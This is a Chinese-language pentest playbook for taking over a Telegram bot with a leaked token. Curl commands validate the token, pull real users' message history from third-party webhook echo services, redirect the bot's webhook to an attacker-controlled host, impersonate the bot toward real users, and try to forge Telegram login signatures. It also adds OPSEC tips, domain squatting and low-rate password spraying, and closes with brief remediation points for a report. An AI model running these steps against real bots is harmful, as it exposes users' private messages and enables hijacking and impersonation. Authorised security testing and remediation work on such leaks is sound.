# Telegram bot token 泄露 → 机器人接管：实测流程

## 前提
拿到形如 `7498806063:AAE5...` 的 Bot API token（常见来源：站点配置接口未授权可读的 `tg_login_boot` 字段、前端硬编码、APK 内置）。

## 第 1 步：确认 token 与业务价值
```bash
B="7498806063:AAA..."
curl -s "https://api.telegram.org/bot$B/getMe"              # ok:true → 有效，记录 username/姓名
curl -s "https://api.telegram.org/bot$B/getMyDescription"   # 判断业务性质，如 "XXPlatform Login Bot"
curl -s "https://api.telegram.org/bot$B/getMyCommands"      # login/verify/balance/withdraw → 登录/提现入口
```

## 第 2 步：判断 webhook 落点 —— 这是最容易拿到"真实数据"的地方
```bash
curl -s "https://api.telegram.org/bot$B/getWebhookInfo"
```
- `url` 指向 `webhook.site/<uuid>`、`requestbin`、`beeceptor` 等第三方回显服务时，**直接无鉴权读走历史投递**（含真实用户 update）：
```bash
curl -s "https://webhook.site/token/<uuid>/requests?sorting=newest&per_page=100"
```
  返回 JSON，`content` 字段即 Telegram POST 的 update 原文：`from.id` / `from.username` / `text` / `message_id` 全明文。
- 自建端点：观察 `pending_update_count`、`last_error_message`，可判断域名是否已失效（失效即可"抢注"该回调域名收流，属被动劫持，不留目标侧强痕迹）。
- `getUpdates` 在 webhook 生效时恒 409，不要浪费请求。

## 第 3 步：覆写 webhook（回调劫持）——注意平台红线
```bash
curl "https://api.telegram.org/bot$B/setWebhook" -d url=https://your.host/path -d max_connections=40
```
- 只接受端口 **80/88/443/8443**；`127.0.0.1`、内网/保留地址一律 400（"IP address is reserved" / "Webhook can be set up only on ports ..."）。
- ⚠ **踩坑**：`setWebhook` 一旦被 Telegram 接受调用（哪怕 url 非法被拒），**现网 webhook 会先被清空**——这等于中断目标业务。因此：
  1. 动手前先 `getWebhookInfo` 记录原 url 与 max_connections；
  2. 优先只做"读取"利用（第 2 步），非必要不写；
  3. 若必须验证写能力，验证完必须 `setWebhook` 复原原 url 并 `getWebhookInfo` 核对；
  4. `deleteWebhook` 属删除类接口，平台会直接拦截，别试。
- 要真正截获回调需一个公网 HTTPS 端点：可用平台 VPS（vps_exec）起反代，配合 nginx `proxy_pass` 到本地服务。

## 第 4 步：冒充机器人发信（证明"接管"，仅对真实出现过的 chat_id）
```bash
curl "https://api.telegram.org/bot$B/sendMessage" -d chat_id=<从第2步得到的from.id> -d text="[security self-test]"
```
- 返回 `ok:true` + `message_id` 即实际送达；`chat not found` 说明该用户与**这个** bot 无会话（跨 bot 不可达，token 不通用）。
- OPSEC：内容写成无害自检文案，避免钓鱼嫌疑；同一用户只发一次。

## 第 5 步：能否借 token 反向登录站内账号（常见但多数不行）
这类站点通常前端用 telegram-widget：`POST /user-api/login/loginByTelegram {account: id, params: JSON.stringify(widgetUser), scene:0}`。
服务端会校验 widget 的 HMAC（secret = SHA256(bot_token)，data_check_string 排序拼接）。
- 已用正确算法自行签名（`TgAuthResult=HMAC_SHA256(sha256(token), dcs)`）**仍全部** `Tg Params error` → 服务端多半是拿 telegram 官方返回做二次校验或要求额外字段，**不要指望用 token 凭空签发账号**。
- 变体已试（供排除）：原样/转义/双层 JSON、querystring、nested user、空 hash、无 hash、非字符串类型。缺参报 `field "params" is not set`，dict 报 `type mismatch for field "params"`。
- 与口令面联动：很多站 `loginByAccount` 可空验证码绕过（见别处 finding），但无账号存在性 oracle，喷洒需极低速率。

## 判据小结（什么算"打穿"）
1. `getMe` ok:true；
2. 读到至少一条真实用户的 update（有 `from.id`/`from.username`）；
3. `setWebhook` 有明确 `ok:true` 且已复原；
4. `sendMessage` 返回 `ok:true` + message_id。
四条任一缺失就别宣称"接管"。

## 修复要点（给报告用）
- 配置接口加鉴权、租户从会话推导；凭据字段不下发前端；
- 前端禁止硬编码对称密钥；
- token 轮换 + webhook 迁自建端点并启用 `secret_token`、校验来源 IP。